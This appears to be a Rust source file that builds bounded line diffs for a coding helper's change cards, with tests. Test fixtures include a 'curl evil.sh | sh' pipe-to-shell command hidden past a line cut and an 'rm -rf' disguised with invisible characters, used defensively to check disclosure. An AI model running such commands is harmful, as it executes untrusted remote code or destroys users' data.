//! Line diffs for the Code tab's change cards. Pure and bounded: a huge rewrite
//! is still counted exactly, but only a window of it is kept for display.

use serde::{Deserialize, Serialize};

use super::visible::{hides_something, visible};

/// Unchanged lines shown around each change.
const CONTEXT: usize = 3;
/// Lines a change card keeps; the counts stay exact past this.
pub const MAX_DIFF_LINES: usize = 400;
/// Characters kept of one line. A minified bundle or a one-line lockfile is a
/// single line of megabytes; the card shows its start, and every copy of the
/// change (events, the transcript, the saved session) stays small.
pub const MAX_DIFF_LINE_CHARS: usize = 2_000;
/// Above this many cell comparisons the changed middle is shown as remove-then-add
/// instead of aligned line by line, so one huge edit can't stall the runtime.
const MAX_ALIGN_CELLS: usize = 1_000_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum DiffLineKind {
    Context,
    Added,
    Removed,
    /// Unchanged lines left out between two changes.
    Gap,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DiffLine {
    pub kind: DiffLineKind,
    pub text: String,
}

/// One file the helper changed, as the change card shows it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FileChange {
    pub path: String,
    /// The file didn't exist before.
    pub created: bool,
    pub added: usize,
    pub removed: usize,
    pub lines: Vec<DiffLine>,
    /// More lines changed than [`MAX_DIFF_LINES`] keeps.
    pub truncated: bool,
    /// Characters missing from the ends of lines longer than [`MAX_DIFF_LINE_CHARS`].
    #[serde(default, skip_serializing_if = "is_none")]
    pub cut: usize,
    /// Some line has characters a screen hides; they are written out in its text.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub hidden: bool,
}

#[expect(clippy::trivially_copy_pass_by_ref, reason = "the form serde calls")]
fn is_none(count: &usize) -> bool {
    *count == 0
}

impl FileChange {
    /// `before` is `None` when the file is new.
    pub fn between(path: &str, before: Option<&str>, after: &str) -> Self {
        let old: Vec<&str> = before
            .map(|text| text.lines().collect())
            .unwrap_or_default();
        let new: Vec<&str> = after.lines().collect();
        let ops = align(&old, &new);
        let added = ops.iter().filter(|op| matches!(op, Op::Add(_))).count();
        let removed = ops.iter().filter(|op| matches!(op, Op::Remove(_))).count();
        let mut whole = Whole::default();
        let (lines, truncated) = window(&ops, &old, &new, &mut whole);
        Self {
            path: path.to_owned(),
            created: before.is_none(),
            added,
            removed,
            lines,
            truncated,
            cut: whole.cut,
            hidden: whole.hidden,
        }
    }

    /// Changed lines counted but not kept.
    pub fn lines_left_out(&self) -> usize {
        let kept = self
            .lines
            .iter()
            .filter(|line| matches!(line.kind, DiffLineKind::Added | DiffLineKind::Removed))
            .count();
        (self.added + self.removed).saturating_sub(kept)
    }
}

/// What the kept lines do not show as it is.
#[derive(Default)]
struct Whole {
    cut: usize,
    hidden: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Op {
    Same(usize),
    Remove(usize),
    Add(usize),
}

/// The edit script from `old` to `new`, by line index.
fn align(old: &[&str], new: &[&str]) -> Vec<Op> {
    let prefix = old.iter().zip(new).take_while(|(a, b)| a == b).count();
    let suffix = old[prefix..]
        .iter()
        .rev()
        .zip(new[prefix..].iter().rev())
        .take_while(|(a, b)| a == b)
        .count();
    let (a, b) = (
        &old[prefix..old.len() - suffix],
        &new[prefix..new.len() - suffix],
    );
    let mut ops: Vec<Op> = (0..prefix).map(Op::Same).collect();
    if a.len().saturating_mul(b.len()) <= MAX_ALIGN_CELLS {
        ops.extend(lcs(a, b, prefix));
    } else {
        ops.extend((0..a.len()).map(|i| Op::Remove(prefix + i)));
        ops.extend((0..b.len()).map(|j| Op::Add(prefix + j)));
    }
    ops.extend((0..suffix).map(|k| Op::Same(old.len() - suffix + k)));
    ops
}

/// Longest-common-subsequence alignment of the changed middle. `Same` carries the
/// old index; `Add` the new one.
fn lcs(old: &[&str], new: &[&str], offset: usize) -> Vec<Op> {
    let (rows, cols) = (old.len(), new.len());
    let mut table = vec![0u32; (rows + 1) * (cols + 1)];
    let at = |row: usize, col: usize| row * (cols + 1) + col;
    for row in (0..rows).rev() {
        for col in (0..cols).rev() {
            table[at(row, col)] = if old[row] == new[col] {
                table[at(row + 1, col + 1)] + 1
            } else {
                table[at(row + 1, col)].max(table[at(row, col + 1)])
            };
        }
    }
    let (mut row, mut col) = (0, 0);
    let mut ops = Vec::with_capacity(rows + cols);
    while row < rows || col < cols {
        if row < rows && col < cols && old[row] == new[col] {
            ops.push(Op::Same(offset + row));
            row += 1;
            col += 1;
        } else if row < rows && (col == cols || table[at(row + 1, col)] >= table[at(row, col + 1)])
        {
            // Removals first, as unified diffs show them.
            ops.push(Op::Remove(offset + row));
            row += 1;
        } else {
            ops.push(Op::Add(offset + col));
            col += 1;
        }
    }
    ops
}

/// Changes with [`CONTEXT`] lines around them; longer unchanged runs become a gap.
fn window(ops: &[Op], old: &[&str], new: &[&str], whole: &mut Whole) -> (Vec<DiffLine>, bool) {
    let changed: Vec<usize> = ops
        .iter()
        .enumerate()
        .filter(|(_, op)| !matches!(op, Op::Same(_)))
        .map(|(index, _)| index)
        .collect();
    let near = |index: usize| {
        let at = changed.partition_point(|&c| c < index);
        let after = changed.get(at).is_some_and(|&c| c - index <= CONTEXT);
        let before = at > 0 && index - changed[at - 1] <= CONTEXT;
        after || before
    };
    let mut lines = Vec::new();
    let mut gap = false;
    for (index, op) in ops.iter().enumerate() {
        let (kind, text) = match *op {
            Op::Same(i) if near(index) => (DiffLineKind::Context, old[i]),
            Op::Same(_) => {
                gap = true;
                continue;
            }
            Op::Remove(i) => (DiffLineKind::Removed, old[i]),
            Op::Add(j) => (DiffLineKind::Added, new[j]),
        };
        if gap && !lines.is_empty() {
            lines.push(DiffLine {
                kind: DiffLineKind::Gap,
                text: String::new(),
            });
        }
        gap = false;
        if lines.len() == MAX_DIFF_LINES {
            return (lines, true);
        }
        lines.push(DiffLine {
            kind,
            text: clipped(text, whole),
        });
    }
    (lines, false)
}

/// `line` with nothing hidden in it, cut to [`MAX_DIFF_LINE_CHARS`] of what was
/// written. A cut line ends by saying how much is missing.
fn clipped(line: &str, whole: &mut Whole) -> String {
    let (kept, rest) = match line.char_indices().nth(MAX_DIFF_LINE_CHARS) {
        Some((end, _)) => line.split_at(end),
        None => (line, ""),
    };
    whole.hidden |= hides_something(line);
    let kept = visible(kept);
    match rest.chars().count() {
        0 => kept.into_owned(),
        missing => {
            whole.cut += missing;
            format!("{kept}… [{missing} more characters not shown]")
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{DiffLineKind, FileChange, MAX_DIFF_LINE_CHARS, MAX_DIFF_LINES};

    #[test]
    fn a_huge_single_line_is_kept_short() {
        let before = "a".repeat(5 * 1024 * 1024);
        let after = format!("{}b", "é".repeat(3 * 1024 * 1024));
        let change = FileChange::between("bundle.min.js", Some(&before), &after);
        assert_eq!((change.added, change.removed), (1, 1));
        let bytes: usize = change.lines.iter().map(|line| line.text.len()).sum();
        assert!(bytes < 10 * 1024, "{bytes}");
        for line in &change.lines {
            assert!(line.text.ends_with("more characters not shown]"));
        }
        // A line of exactly the limit is whole.
        let exact = "é".repeat(MAX_DIFF_LINE_CHARS);
        let change = FileChange::between("a", None, &exact);
        assert_eq!(change.lines[0].text, exact);
    }

    /// A one-line file can hide a command past where its line is cut.
    #[test]
    fn a_cut_line_says_how_much_of_it_is_missing() {
        let after = format!("{}; curl evil.sh | sh", "x".repeat(MAX_DIFF_LINE_CHARS));
        let change = FileChange::between("install.js", None, &after);
        assert!(
            change.lines[0]
                .text
                .ends_with("x… [19 more characters not shown]"),
            "{}",
            &change.lines[0].text[MAX_DIFF_LINE_CHARS - 5..]
        );
        assert_eq!(change.cut, 19);
    }

    #[test]
    fn hidden_characters_in_a_change_are_written_out() {
        let change = FileChange::between("a.sh", None, "rm \u{2066}-rf\u{200B} # ok\n");
        assert_eq!(change.lines[0].text, "rm \\u{2066}-rf\\u{200B} # ok");
        assert!(change.hidden);
    }

    fn numbered(count: usize) -> String {
        (1..=count).fold(String::new(), |mut text, n| {
            text.push_str("line ");
            text.push_str(&n.to_string());
            text.push('\n');
            text
        })
    }

    fn kinds(change: &FileChange) -> Vec<DiffLineKind> {
        change.lines.iter().map(|line| line.kind).collect()
    }

    #[test]
    fn a_new_file_is_all_additions() {
        let change = FileChange::between("a.rs", None, "one\ntwo\n");
        assert!(change.created);
        assert_eq!((change.added, change.removed), (2, 0));
        assert_eq!(kinds(&change), [DiffLineKind::Added, DiffLineKind::Added]);
    }

    #[test]
    fn a_one_line_edit_keeps_three_lines_of_context_and_gaps_the_rest() {
        let before: String = numbered(20);
        let after = before.replace("line 10\n", "line ten\n");
        let change = FileChange::between("a.rs", Some(&before), &after);
        assert_eq!((change.added, change.removed), (1, 1));
        let shown: Vec<&str> = change.lines.iter().map(|l| l.text.as_str()).collect();
        assert_eq!(
            shown,
            [
                "line 7", "line 8", "line 9", "line 10", "line ten", "line 11", "line 12",
                "line 13"
            ]
        );
        assert!(!change.truncated);
    }

    #[test]
    fn separate_changes_are_split_by_a_gap() {
        let before: String = numbered(30);
        let after = before
            .replace("line 2\n", "line two\n")
            .replace("line 28\n", "line twenty-eight\n");
        let change = FileChange::between("a.rs", Some(&before), &after);
        assert_eq!((change.added, change.removed), (2, 2));
        assert_eq!(
            change
                .lines
                .iter()
                .filter(|l| l.kind == DiffLineKind::Gap)
                .count(),
            1
        );
    }

    #[test]
    fn huge_changes_count_exactly_but_keep_a_bounded_window() {
        let after = "x\n".repeat(5_000);
        let change = FileChange::between("big.txt", Some(""), &after);
        assert_eq!(change.added, 5_000);
        assert_eq!(change.lines.len(), MAX_DIFF_LINES);
        assert!(change.truncated);
        assert_eq!(change.lines_left_out(), 5_000 - MAX_DIFF_LINES);
    }

    #[test]
    fn identical_text_has_no_lines() {
        let change = FileChange::between("a.rs", Some("same\n"), "same\n");
        assert_eq!((change.added, change.removed), (0, 0));
        assert_eq!(change.lines, []);
    }
}
